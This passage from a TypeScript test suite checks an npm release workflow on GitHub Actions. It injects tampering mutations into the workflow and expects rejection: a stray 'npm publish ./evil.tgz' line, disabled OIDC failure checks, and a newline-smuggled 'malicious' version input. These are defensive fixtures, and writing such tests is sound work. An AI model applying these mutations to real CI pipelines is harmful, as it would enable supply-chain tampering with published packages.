        rejects(preOidcStep, 'publish or stage call outside the publish step')
        rejects(preOidcStep, 'expected exactly one npm publish step, got 2')
      }
      rejects(
        replaceExact(workflowText, '          INPUT_EXPECT_VERSION: ${{ inputs.expect_version }}\n        run: |\n          set -euo pipefail\n          version=', '          INPUT_EXPECT_VERSION: ${{ inputs.expect_version }}\n          EXTRA: npm publish ./evil.tgz\n        run: |\n          set -euo pipefail\n          version='),
        'publish or stage call outside the publish step at jobs.release.steps',
      )
    })

    it('weakening 7: upload-artifact with retention-days or another unreviewed input', () => {
      rejects(
        replaceExact(workflowText, '          if-no-files-found: error\n', '          if-no-files-found: error\n          retention-days: 1\n'),
        'actions/upload-artifact with key "retention-days" is not allowed',
      )
    })

    it('weakening 8: working-directory on the publish step or in the job defaults', () => {
      rejects(
        replaceExact(workflowText, `      - name: ${EXPECTED_PUBLISH_STEP_NAME}\n`, `      - name: ${EXPECTED_PUBLISH_STEP_NAME}\n        working-directory: server\n`),
        'key "working-directory" is not allowed',
      )
      rejects(
        replaceExact(workflowText, '      run:\n        shell: bash\n', '      run:\n        shell: bash\n        working-directory: server\n'),
        'job release: defaults.run key "working-directory" is not allowed',
      )
    })

    it('weakening 9: a strategy matrix that runs the job more than once', () => {
      rejects(
        replaceExact(workflowText, '    runs-on: ubuntu-24.04\n', '    runs-on: ubuntu-24.04\n    strategy:\n      matrix:\n        shard: [1, 2]\n'),
        'job release: key "strategy" is not allowed',
      )
    })

    it('weakening 10: the OIDC step keeping its name but passing, or reporting no publisher, on 5xx', async () => {
      const exhaustedTransient = '                  console.error(`${label} returned HTTP ${response.status} after ${maxAttempts} attempts.`);\n                  process.exit(1);\n'
      const exitZeroOn5xx = replaceExact(
        workflowText,
        exhaustedTransient,
        exhaustedTransient.replace('process.exit(1);', 'process.exit(0);'),
      )
      expect(await releaseWorkflowViolations(exitZeroOn5xx)).toEqual(expect.arrayContaining([
        'oidc-probe: exchange HTTP 503 on every attempt must fail the OIDC step, got exit 0',
      ]))

      const missingOn5xx = replaceExact(
        replaceExact(workflowText, 'const isTransient = (status) => status === 429 || status >= 500;', 'const isTransient = (status) => status === 429;'),
        'if (exchange.status === 401 || exchange.status === 403 || exchange.status === 404) {',
        'if (exchange.status === 401 || exchange.status === 403 || exchange.status === 404 || exchange.status >= 500) {',
      )
      expect(await releaseWorkflowViolations(missingOn5xx)).toEqual(expect.arrayContaining([
        'oidc-probe: exchange HTTP 503 on every attempt must report "", got "publisher=missing\\n"',
        'oidc-probe: exchange HTTP 503, 502, then 201 must report "publisher=present\\n", got "publisher=missing\\n"',
      ]))

      const noRetry = replaceExact(workflowText, 'const maxAttempts = 5;', 'const maxAttempts = 1;')
      expect(await releaseWorkflowViolations(noRetry)).toEqual(expect.arrayContaining([
        'oidc-probe: exchange HTTP 429, then 201 must pass the OIDC step, got exit 1',
      ]))
    }, testBudget(90_000))

    it('a trusted publisher step that is missing, conditional, or passes without publisher=present', () => {
      const publisherHeader = `      - name: ${EXPECTED_PUBLISHER_STEP_NAME}\n`
      rejects(
        replaceExact(workflowText, publisherHeader, `${publisherHeader}        if: false\n`),
        'must not set if',
      )
      rejects(
        replaceExact(workflowText, '          OIDC_PUBLISHER: ${{ steps.oidc.outputs.publisher }}\n', '          OIDC_PUBLISHER: present\n'),
        'trusted-publisher: env must be exactly',
      )
      rejects(
        replaceExact(workflowText, '        id: oidc\n', '        id: exchange\n'),
        'the OIDC step must have id "oidc"',
      )
      rejects(
        replaceExact(workflowText, publisherHeader, '      - name: Confirm the publisher\n'),
        `trusted-publisher: expected exactly one step named "${EXPECTED_PUBLISHER_STEP_NAME}", got 0`,
      )
      rejects(
        replaceExact(workflowText, '            exit 1\n          fi\n          echo "npm trusted publisher: present"\n', '            exit 0\n          fi\n          echo "npm trusted publisher: present"\n'),
        'the step must fail unless the OIDC step reported publisher=present',
      )
    })
  })

  it('executes the workflow branch guard and refuses every ref except refs/heads/stable', async () => {
    const steps = loadWorkflowSteps()
    const guardRun = String(steps[0].run)

    expect((await runBashStep(guardRun, { ACTUAL_REF: 'refs/heads/stable' })).code).toBe(0)
    for (const ref of ['refs/heads/main', 'refs/pull/12/merge', 'refs/tags/v0.11.2', '']) {
      const result = await runBashStep(guardRun, { ACTUAL_REF: ref })
      expect(result.code).not.toBe(0)
      expect(result.stderr).toContain('refs/heads/stable')
    }
  })

  it('executes the workflow input validator and enforces strict patterns and SHA match for publish', async () => {
    const steps = loadWorkflowSteps()
    const validateRun = String(steps[1].run)
    const sha = 'a'.repeat(40)
    const otherSha = 'b'.repeat(40)

    expect(
      (await runBashStep(validateRun, {
        INPUT_MODE: 'preflight',
        INPUT_EXPECT_SHA: '',
        INPUT_EXPECT_VERSION: '',
        ACTUAL_SHA: sha,
      })).code,
    ).toBe(0)

    expect(
      (await runBashStep(validateRun, {
        INPUT_MODE: 'dry-run',
        INPUT_EXPECT_SHA: '',
        INPUT_EXPECT_VERSION: '',
        ACTUAL_SHA: sha,
      })).code,
    ).toBe(0)

    expect(
      (await runBashStep(validateRun, {
        INPUT_MODE: 'publish',
        INPUT_EXPECT_SHA: sha,
        INPUT_EXPECT_VERSION: serverManifest.version,
        ACTUAL_SHA: sha,
      })).code,
    ).toBe(0)

    expect(
      (await runBashStep(validateRun, {
        INPUT_MODE: 'publish',
        INPUT_EXPECT_SHA: otherSha,
        INPUT_EXPECT_VERSION: serverManifest.version,
        ACTUAL_SHA: sha,
      })).code,
    ).not.toBe(0)

    expect(
      (await runBashStep(validateRun, {
        INPUT_MODE: 'publish',
        INPUT_EXPECT_SHA: '',
        INPUT_EXPECT_VERSION: serverManifest.version,
        ACTUAL_SHA: sha,
      })).code,
    ).not.toBe(0)

    expect(
      (await runBashStep(validateRun, {
        INPUT_MODE: 'publish',
        INPUT_EXPECT_SHA: sha,
        INPUT_EXPECT_VERSION: `${serverManifest.version}\nmalicious`,
        ACTUAL_SHA: sha,
      })).code,
    ).not.toBe(0)

    expect(
      (await runBashStep(validateRun, {
        INPUT_MODE: 'invalid',
        INPUT_EXPECT_SHA: '',
        INPUT_EXPECT_VERSION: '',
        ACTUAL_SHA: sha,
      })).code,
    ).not.toBe(0)
  })

  it('executes the workflow npm >= 11.5.1 and manifest version guard', async () => {
    const steps = loadWorkflowSteps()
    const guardStep = steps.find(
      (step) => typeof step.run === 'string' && step.run.includes('npm --version'),
    )
    expect(guardStep).toBeDefined()
    const guardRun = String(guardStep?.run)

    const fakeBin = await mkdtemp(join(tmpdir(), 'vb-release-wf-npm-'))
    try {
      const fakeNpm = join(fakeBin, 'npm')
      await writeFile(fakeNpm, '#!/bin/sh\necho "$FAKE_NPM_VERSION"\n')
      await chmod(fakeNpm, 0o755)
      const pathWithFake = `${fakeBin}${delimiter}${process.env.PATH ?? ''}`

      const oldNpm = await runBashStep(guardRun, {
        PATH: pathWithFake,
        FAKE_NPM_VERSION: '11.5.0',
        INPUT_MODE: 'preflight',
        INPUT_EXPECT_VERSION: '',
      })
      expect(oldNpm.code).not.toBe(0)
      expect(oldNpm.stderr).toContain('11.5.1')

      const minNpm = await runBashStep(guardRun, {
        PATH: pathWithFake,
        FAKE_NPM_VERSION: '11.5.1',
        INPUT_MODE: 'publish',
        INPUT_EXPECT_VERSION: serverManifest.version,
      })
      expect(minNpm.code).toBe(0)

      const wrongVersion = await runBashStep(guardRun, {
        PATH: pathWithFake,
        FAKE_NPM_VERSION: '11.21.3',
        INPUT_MODE: 'publish',
        INPUT_EXPECT_VERSION: '9.9.9',
      })
      expect(wrongVersion.code).not.toBe(0)
      expect(wrongVersion.stderr).toContain('expect_version')
    } finally {
      await rm(fakeBin, { recursive: true, force: true })
    }
  })

  it('executes the publish step so dry-run passes --force for already-published versions while publish never passes --force', async () => {
    const steps = loadWorkflowSteps()
    const publishStep = steps.find(
      (step) => typeof step.run === 'string' && step.run.includes('npm publish "$tarball"'),
    )
    expect(publishStep).toBeDefined()
    const publishRun = String(publishStep?.run)

    const scratch = await mkdtemp(join(tmpdir(), 'vb-release-wf-pub-'))
    try {
      const fakeBin = join(scratch, 'bin')
      const runnerTemp = join(scratch, 'runner-temp')
      const packDir = join(runnerTemp, 'pack')
      const logFile = join(scratch, 'npm-args.log')
      const tarball = join(packDir, `videobook-${serverManifest.version}.tgz`)
      await Promise.all([
        mkdir(fakeBin, { recursive: true }),
        mkdir(packDir, { recursive: true }),
      ])
      await writeFile(tarball, 'fake tarball payload\n')
      const fakeNpm = join(fakeBin, 'npm')
      await writeFile(
        fakeNpm,
        [
          `#!${process.execPath}`,
          'const fs = require("node:fs")',
          'const args = process.argv.slice(2)',
          'fs.writeFileSync(process.env.FAKE_NPM_LOG, JSON.stringify(args))',
          'if (args.includes("--dry-run") && !args.includes("--force")) {',
          '  process.stderr.write("You cannot publish over the previously published versions\\n")',
          '  process.exit(1)',
          '}',
          'process.stdout.write("Tarball Contents\\npackage.json\\nintegrity: sha512-fake\\n")',
        ].join('\n'),
      )
      await chmod(fakeNpm, 0o755)
      const pathWithFake = `${fakeBin}${delimiter}${process.env.PATH ?? ''}`

      const dryRunResult = await runBashStep(publishRun, {
        PATH: pathWithFake,
        RUNNER_TEMP: runnerTemp,
        FAKE_NPM_LOG: logFile,
        INPUT_MODE: 'dry-run',
        INPUT_EXPECT_VERSION: '',
      })
      expect(dryRunResult.code).toBe(0)
      expect(dryRunResult.stdout).toContain('Tarball Contents')
      expect(dryRunResult.stdout).toContain('integrity: sha512-')
      const dryRunArgs = JSON.parse(await readFile(logFile, 'utf8')) as string[]
      expect(dryRunArgs).toEqual([
        'publish',
        tarball,
        '--access',
        'public',
        '--tag',
        'latest',
        '--dry-run',
        '--force',
        '--loglevel=verbose',
      ])

      const publishResult = await runBashStep(publishRun, {
        PATH: pathWithFake,
        RUNNER_TEMP: runnerTemp,
        FAKE_NPM_LOG: logFile,
        INPUT_MODE: 'publish',
        INPUT_EXPECT_VERSION: serverManifest.version,
      })
      expect(publishResult.code).toBe(0)
      const publishArgs = JSON.parse(await readFile(logFile, 'utf8')) as string[]
      expect(publishArgs).toEqual([
        'publish',
        tarball,
        '--access',
        'public',
        '--tag',
        'latest',
      ])
      expect(publishArgs).not.toContain('--force')
      expect(publishArgs).not.toContain('-f')
      expect(publishArgs).not.toContain('--dry-run')

      const badModeResult = await runBashStep(publishRun, {
        PATH: pathWithFake,
        RUNNER_TEMP: runnerTemp,
        FAKE_NPM_LOG: logFile,
        INPUT_MODE: 'preflight',
        INPUT_EXPECT_VERSION: '',
      })
      expect(badModeResult.code).not.toBe(0)
      expect(badModeResult.stderr).toContain('Unexpected mode')
    } finally {
      await rm(scratch, { recursive: true, force: true })
    }
  })
})
